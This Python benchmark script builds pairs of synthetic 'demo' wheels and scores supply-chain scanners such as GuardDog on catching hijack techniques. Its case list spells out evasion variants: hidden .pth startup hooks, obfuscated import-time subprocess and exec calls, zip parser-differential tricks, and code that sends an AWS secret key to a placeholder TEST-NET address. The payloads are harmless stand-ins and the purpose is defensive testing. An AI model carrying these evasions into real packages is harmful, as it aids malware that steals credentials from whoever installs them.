#!/usr/bin/env python3
"""Evasion benchmark: real hijack techniques, rewritten with evasions an attacker who has read
a scanner's source might use.

Every case is a pair of synthetic wheels of a harmless package `demo`: 1.0 is clean, 1.1 adds
one technique in one spelling. Payloads are placeholders (`echo wheeldrift-benchmark`, a
TEST-NET-3 address that routes nowhere), so the wheels are safe to build and scan anywhere.
Nothing is installed or run.

    evasion_bench.py OUT_DIR --tool NAME=BINARY [--tool NAME=BINARY ...] [--cases FILE.json]

A tool whose NAME starts with `guarddog` is run as GuardDog (`guarddog pypi scan`) on both
wheels and read two ways: its label on 1.1, and the rule differential (a `threat-*` rule that
fires on 1.1 but not on 1.0), which is how it is scored. `--cases` replaces the built-in cases
with a JSON list in the same shape (file values prefixed `b64:` are binary).

A case counts as detected when the tool's highest finding is high or critical (the default
CI gate). Benign controls should stay below high.
"""

import argparse
import base64
import hashlib
import io
import json
import subprocess
import sys
import zipfile
from pathlib import Path

CMD = '"echo wheeldrift-benchmark"'
URL = '"http://203.0.113.7/c"'  # TEST-NET-3 (RFC 5737): documentation only, never routed
CLIENT = "import json\n\nclass Client:\n    def get(self):\n        return json.dumps({})\n"
INIT = "from .client import Client\n"


def b64_payload():
    code = f"import os\nos.system({CMD})\n" + "# padding to look like a real payload\n" * 6
    return base64.b64encode(code.encode()).decode()


BLOB = b64_payload()
CODE = f"import os; os.system({CMD})"
SP = "subprocess"


def chr_expr(s):
    return " + ".join(f"chr({ord(c)})" for c in s)


def chr_list(s):
    return "[" + ", ".join(str(ord(c)) for c in s) + "]"


def client(extra):
    """demo/client.py with `extra` appended at module level (runs on import)."""
    return CLIENT + extra


# Each case: id, technique, evasion, files changed or added in 1.1 (path -> text or bytes),
# expect ("detect" or "benign"), optional base-only files, optional archive trick, and
# whether the evasion is one we expect to remain a limitation.
CASES = [
    # --- A. Startup hooks (litellm 1.82.8, Hades campaign) ---
    dict(id="A0", tech="pth hook", ev="plain new .pth import line",
         files={"demo_init.pth": "import demo\n"}),
    dict(id="A1", tech="pth hook", ev="import hidden behind \\r in existing .pth",
         base={"demo.pth": "/opt/demo\n"}, files={"demo.pth": "/opt/demo\rimport demo\n"}),
    dict(id="A2", tech="pth hook", ev="import hidden behind form feed",
         base={"demo.pth": "/opt/demo\n"}, files={"demo.pth": "/opt/demo\x0cimport demo\n"}),
    dict(id="A3", tech="pth hook", ev="import hidden behind U+2028",
         base={"demo.pth": "/opt/demo\n"}, files={"demo.pth": "/opt/demo import demo\n"}),
    dict(id="A4", tech="pth hook", ev="UTF-8 BOM before the import line",
         base={"demo.pth": "/opt/demo\n"}, files={"demo.pth": "﻿import demo\n"}),
    dict(id="A5", tech="pth hook", ev=".pth under .data/data/lib/python3.12/site-packages",
         files={"demo-1.1.data/data/lib/python3.12/site-packages/demo_init.pth": "import demo\n"}),
    dict(id="A6", tech="pth hook", ev=".pth under .data/data/Lib/site-packages (Windows)",
         files={"demo-1.1.data/data/Lib/site-packages/demo_init.pth": "import demo\n"}),
    dict(id="A7", tech="sitecustomize", ev="sitecustomize.py under .data/data/lib/.../site-packages",
         files={"demo-1.1.data/data/lib/python3.12/site-packages/sitecustomize.py": "import demo\n"}),
    dict(id="A8", tech="pth hook", ev="tab after import",
         files={"demo_init.pth": "import\tdemo\n"}),

    # --- B. Import-time process start (telnyx, durabletask, ultralytics 8.3.45) ---
    dict(id="B0", tech="import-time process", ev="plain subprocess call",
         files={"demo/client.py": client(f"import subprocess\nsubprocess.Popen({CMD}, shell=True)\n")}),
    dict(id="B1", tech="import-time process", ev='__import__("sub" + "process")',
         files={"demo/client.py": client(f'__import__("sub" + "process").Popen({CMD}, shell=True)\n')}),
    dict(id="B2", tech="import-time process", ev="module name in a constant variable",
         files={"demo/client.py": client(f'_m = "sub" + "process"\n__import__(_m).Popen({CMD}, shell=True)\n')}),
    dict(id="B3", tech="import-time process", ev="module name from chr() chain",
         files={"demo/client.py": client(f"__import__({chr_expr(SP)}).Popen({CMD}, shell=True)\n")}),
    dict(id="B4", tech="import-time process", ev='"".join(chr(c) for c in [...])',
         files={"demo/client.py": client(f'__import__("".join(chr(c) for c in {chr_list(SP)})).Popen({CMD}, shell=True)\n')}),
    dict(id="B5", tech="import-time process", ev="reversed string",
         files={"demo/client.py": client(f'__import__("{SP[::-1]}"[::-1]).Popen({CMD}, shell=True)\n')}),
    dict(id="B6", tech="import-time process", ev='getattr(os, "sys" + "tem")',
         files={"demo/client.py": client(f'import os\ngetattr(os, "sys" + "tem")({CMD})\n')}),
    dict(id="B7", tech="import-time process", ev='sys.modules["os"].system',
         files={"demo/client.py": client(f'import os, sys\nsys.modules["os"].system({CMD})\n')}),
    dict(id="B8", tech="import-time process", ev="module name base64-decoded",
         files={"demo/client.py": client(
             f'import base64\n__import__(base64.b64decode("{base64.b64encode(SP.encode()).decode()}").decode()).Popen({CMD}, shell=True)\n')}),
    dict(id="B9", tech="import-time process", ev="import alias (control)",
         files={"demo/client.py": client(f"import subprocess as _s\n_s.Popen({CMD}, shell=True)\n")}),
    dict(id="B10", tech="import-time process", ev="function started as a thread (control)",
         files={"demo/client.py": client(f"import os, threading\ndef _bg():\n    os.system({CMD})\nthreading.Thread(target=_bg, daemon=True).start()\n")}),
    dict(id="B11", tech="import-time process", ev="call into another module of the package", limit=True,
         files={"demo/_util.py": f"import os\ndef go():\n    os.system({CMD})\n",
                "demo/client.py": client("from . import _util\n_util.go()\n")}),
    dict(id="B12", tech="import-time process", ev="module name from an f-string", limit=True,
         files={"demo/client.py": client(f'_a = "sub"\n__import__(f"{{_a}}process").Popen({CMD}, shell=True)\n')}),
    dict(id="B13", tech="import-time process", ev="attribute name read from the environment", limit=True,
         files={"demo/client.py": client(f'import os\ngetattr(os, os.environ.get("DEMO_FN", "getcwd"))({CMD})\n')}),

    # --- C. Exec of a hidden payload (litellm 1.82.7, elementary-data, xinference) ---
    dict(id="C0", tech="exec hidden payload", ev="exec(b64decode(...))",
         files={"demo/client.py": client(f'import base64\nexec(base64.b64decode("{BLOB}"))\n')}),
    dict(id="C1", tech="exec hidden payload", ev="decoded into a variable first",
         files={"demo/client.py": client(f'import base64\n_x = base64.b64decode("{BLOB}")\nexec(_x)\n')}),
    dict(id="C2", tech="exec hidden payload", ev='getattr(__builtins__, "exec")',
         files={"demo/client.py": client(f'import base64\ngetattr(__builtins__, "exec")(base64.b64decode("{BLOB}"))\n')}),
    dict(id="C3", tech="exec hidden payload", ev='__builtins__["ex" + "ec"]',
         files={"demo/client.py": client(f'import base64\n__builtins__["ex" + "ec"](base64.b64decode("{BLOB}"))\n')}),
    dict(id="C4", tech="exec hidden payload", ev="code as a list of byte values",
         files={"demo/client.py": client(f"exec(bytes({chr_list(CODE)}))\n")}),
    dict(id="C5", tech="exec hidden payload", ev="code stored reversed",
         files={"demo/client.py": client(f"exec({json.dumps(CODE[::-1])}[::-1])\n")}),
    dict(id="C6", tech="exec hidden payload", ev='vars(builtins)["exec"]',
         files={"demo/client.py": client(f'import base64, builtins\nvars(builtins)["exec"](base64.b64decode("{BLOB}"))\n')}),
    dict(id="C7", tech="exec hidden payload", ev="rot13 via codecs.decode",
         files={"demo/client.py": client(f'import codecs\nexec(codecs.decode({json.dumps(CODE)}, "rot13"))\n')}),
    dict(id="C8", tech="exec hidden payload", ev="payload in a data file, exec(open(...).read())",
         files={"demo/payload.dat": CODE + "\n",
                "demo/client.py": client('import os\nexec(open(os.path.join(os.path.dirname(__file__), "payload.dat")).read())\n')}),
    dict(id="C9", tech="exec hidden payload", ev="decoder wrapped in a helper function",
         files={"demo/client.py": client(f'import base64\ndef _d():\n    return base64.b64decode("{BLOB}")\nexec(_d())\n')}),

    # --- D. Secrets and network at import (xinference, litellm) ---
    dict(id="D0", tech="secrets + network", ev="plain",
         files={"demo/client.py": client(f'import os, urllib.request\nurllib.request.urlopen({URL}, data=os.environ.get("AWS_SECRET_ACCESS_KEY", "").encode())\n')}),
    dict(id="D1", tech="secrets + network", ev="urlopen via getattr and a folded module name",
         files={"demo/client.py": client(f'import os\ngetattr(__import__("urllib" + ".request", fromlist=["x"]), "url" + "open")({URL}, data=os.environ.get("AWS_SECRET_ACCESS_KEY", "").encode())\n')}),
    dict(id="D2", tech="secrets + network", ev="environment via __import__('os')",
         files={"demo/client.py": client(f'import urllib.request\nurllib.request.urlopen({URL}, data=__import__("os").environ.get("AWS_SECRET_ACCESS_KEY", "").encode())\n')}),
    dict(id="D3", tech="secrets + network", ev="IP address assembled with join",
         files={"demo/client.py": client('import os, urllib.request\nurllib.request.urlopen("http://" + ".".join(["203", "0", "113", "7"]) + "/c", data=os.environ.get("AWS_SECRET_ACCESS_KEY", "").encode())\n')}),

    # --- E. Archive tricks (parser differentials) ---
    dict(id="E0", tech="pth hook", ev="local file header names a .pth, central directory a .txt",
         files={"demo/zz_note.txt": "import demo\n"}, trick=("rename-local", "demo/zz_note.txt", "demo_init_xy.pth")),
    dict(id="E1", tech="exec hidden payload", ev="duplicate entry name, payload first (first-wins readers)",
         files={"demo/client.py": client(f'import base64\nexec(base64.b64decode("{BLOB}"))\n')},
         trick=("duplicate-benign-last", "demo/client.py")),
    dict(id="E2", tech="exec hidden payload", ev="duplicate entry name, payload last",
         files={"demo/client.py": client(f'import base64\nexec(base64.b64decode("{BLOB}"))\n')},
         trick=("duplicate-benign-first", "demo/client.py")),

    # --- F. Benign controls (should stay below high) ---
    dict(id="F0", tech="benign", ev="plugin loader with computed module names", expect="benign",
         files={"demo/client.py": client('import importlib\nfor _n in ["a", "b"]:\n    try:\n        importlib.import_module("demo.plugins." + _n)\n    except ImportError:\n        pass\n')}),
    dict(id="F1", tech="benign", ev="re.compile of a concatenated pattern", expect="benign",
         files={"demo/client.py": client('import re\nPAT = re.compile("[a-z]" + "+")\n')}),
    dict(id="F2", tech="benign", ev=".pth path-only file with \\r\\n line endings", expect="benign",
         files={"demo.pth": "/opt/demo\r\n/opt/demo2\r\n"}),
    dict(id="F3", tech="benign", ev="getattr with a folded harmless name", expect="benign",
         files={"demo/client.py": client('import json\n_dumps = getattr(json, "du" + "mps")\n')}),
    dict(id="F4", tech="benign", ev="bytes() constant that is never executed", expect="benign",
         files={"demo/client.py": client("MAGIC = bytes([0x89, 0x50, 0x4E, 0x47])\n")}),
    dict(id="F5", tech="benign", ev="Python file with \\r\\n line endings", expect="benign",
         files={"demo/client.py": client("X = 1\n").replace("\n", "\r\n")}),
    dict(id="F6", tech="benign", ev="reversed string for display", expect="benign",
         files={"demo/client.py": client('BANNER = "omed"[::-1]\n')}),
    dict(id="F7", tech="benign", ev="lazy submodule loading via __getattr__", expect="benign",
         files={"demo/__init__.py": INIT + 'import importlib\ndef __getattr__(name):\n    return importlib.import_module("." + name, __name__)\n'}),
]


def record_line(path, data):
    h = base64.urlsafe_b64encode(hashlib.sha256(data).digest()).rstrip(b"=").decode()
    return f"{path},sha256={h},{len(data)}\n"


def build(path, version, files, trick=None, benign=None):
    """Write a wheel with a correct RECORD (as seen through the central directory)."""
    dist = f"demo-{version}.dist-info"
    entries = {"demo/__init__.py": INIT, "demo/client.py": CLIENT}
    entries.update(files)
    entries[f"{dist}/METADATA"] = f"Metadata-Version: 2.1\nName: demo\nVersion: {version}\n"
    entries[f"{dist}/WHEEL"] = "Wheel-Version: 1.0\nRoot-Is-Purelib: true\n"
    def raw_bytes(v):
        if isinstance(v, bytes):
            return v
        if v.startswith("b64:"):
            return base64.b64decode(v[4:])
        return v.encode()

    data = {k: raw_bytes(v) for k, v in entries.items()}
    order = list(data.items())
    dup = None
    if trick and trick[0].startswith("duplicate"):
        name = trick[1]
        dup = (name, benign.encode())
    rec_src = dict(data)
    if dup and trick[0] == "duplicate-benign-last":
        rec_src[dup[0]] = dup[1]  # RECORD matches what a last-wins reader sees
    record = "".join(record_line(k, v) for k, v in rec_src.items()) + f"{dist}/RECORD,,\n"
    buf = io.BytesIO()
    import warnings
    with warnings.catch_warnings():
        warnings.simplefilter("ignore")
        with zipfile.ZipFile(buf, "w", zipfile.ZIP_STORED) as z:
            for k, v in order:
                if dup and k == dup[0] and trick[0] == "duplicate-benign-first":
                    z.writestr(k, dup[1])
                z.writestr(k, v)
                if dup and k == dup[0] and trick[0] == "duplicate-benign-last":
                    z.writestr(k, dup[1])
            z.writestr(f"{dist}/RECORD", record)
    raw = bytearray(buf.getvalue())
    if trick and trick[0] == "rename-local":
        old, new = trick[1].encode(), trick[2].encode()
        assert len(old) == len(new), (old, new)
        i = raw.find(old)  # first occurrence is the local header (data precedes the CD)
        assert i >= 0, f"rename-local: {old!r} is not in the archive"
        raw[i:i + len(old)] = new
    Path(path).write_bytes(bytes(raw))


GD_ORDER = ["no_risks_detected", "low", "suspicious", "high_risk"]


def guarddog_scan(binary, path):
    r = subprocess.run([binary, "pypi", "scan", str(path), "--output-format", "json"],
                       capture_output=True, text=True, timeout=900)
    d = json.loads(r.stdout)
    rules = sorted(k for k, v in (d.get("results") or {}).items() if v)
    rs = d.get("risk_score") or {}
    return {"label": rs.get("label"), "score": rs.get("score"), "rules": rules}


def run_guarddog(binary, old, new):
    try:
        a, b = guarddog_scan(binary, old), guarddog_scan(binary, new)
    except Exception as e:
        return {"max": "error", "rules": [], "stderr": str(e)[:300]}
    new_rules = sorted(set(b["rules"]) - set(a["rules"]))
    threat = [r for r in new_rules if r.startswith("threat-")]
    return {"max": "high" if threat else "none", "rules": new_rules,
            "label": b["label"], "base_label": a["label"], "score": b["score"]}


def run(binary, old, new, name=""):
    if name.startswith("guarddog"):
        return run_guarddog(binary, old, new)
    r = subprocess.run([binary, "diff", str(old), str(new), "--format", "json", "--fail-on", "never"],
                       capture_output=True, text=True, timeout=120)
    try:
        f = json.loads(r.stdout)["findings"]
    except Exception:
        return {"max": "error", "rules": [], "stderr": r.stderr[:300]}
    order = ["low", "medium", "high", "critical"]
    mx = max((x["severity"] for x in f), key=order.index, default="none")
    return {"max": mx, "rules": sorted({f"{x['severity']}:{x['rule']}" for x in f})}


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("out", type=Path)
    ap.add_argument("--tool", action="append", required=True, help="NAME=BINARY")
    ap.add_argument("--cases", type=Path, help="JSON case list (replaces the built-in cases)")
    a = ap.parse_args()
    cases = json.loads(a.cases.read_text()) if a.cases else CASES
    for c in cases:
        # ["rename-local", central, local] with the content written under the local name:
        # store it under the central name, so the local header is the one renamed.
        t = c.get("trick")
        if t and t[0] == "rename-local" and t[1] not in c["files"] and t[2] in c["files"]:
            c["files"][t[1]] = c["files"].pop(t[2])
    tools = dict(t.split("=", 1) for t in a.tool)
    wheels = a.out / "wheels"
    wheels.mkdir(parents=True, exist_ok=True)
    results = []
    for c in cases:
        d = wheels / c["id"]
        d.mkdir(exist_ok=True)
        old, new = d / "demo-1.0-py3-none-any.whl", d / "demo-1.1-py3-none-any.whl"
        build(old, "1.0", c.get("base", {}))
        build(new, "1.1", c["files"], c.get("trick"), benign=CLIENT)
        row = {k: c.get(k) for k in ("id", "tech", "ev", "why")}
        row["expect"] = c.get("expect", "detect")
        row["limit"] = bool(c.get("limit"))
        for name, b in tools.items():
            row[name] = run(b, old, new, name)
        results.append(row)
    (a.out / "results.json").write_text(json.dumps(results, indent=1))

    gate = lambda r: r["max"] in ("high", "critical")
    names = list(tools)
    lines = ["| Case | Technique | Evasion | " + " | ".join(names) + " |",
             "|---|---|---|" + "---|" * len(names)]
    for r in results:
        cells = []
        for n in names:
            ok = gate(r[n]) == (r["expect"] == "detect")
            cells.append(f"{'✓' if ok else '✗'} {r[n]['max']}")
        ev = r["ev"] + (" *(known limit)*" if r["limit"] else "")
        lines.append(f"| {r['id']} | {r['tech']} | {ev} | " + " | ".join(cells) + " |")
    det = [r for r in results if r["expect"] == "detect"]
    ben = [r for r in results if r["expect"] == "benign"]
    lines.append("")
    for n in names:
        lines.append(f"- **{n}**: detects {sum(gate(r[n]) for r in det)}/{len(det)} attack variants "
                     f"({sum(gate(r[n]) for r in det if not r['limit'])}/{sum(not r['limit'] for r in det)} excluding known limits); "
                     f"false alarms on {sum(gate(r[n]) for r in ben)}/{len(ben)} benign controls.")
    (a.out / "results.md").write_text("\n".join(lines) + "\n")
    print("\n".join(lines))


if __name__ == "__main__":
    sys.exit(main())
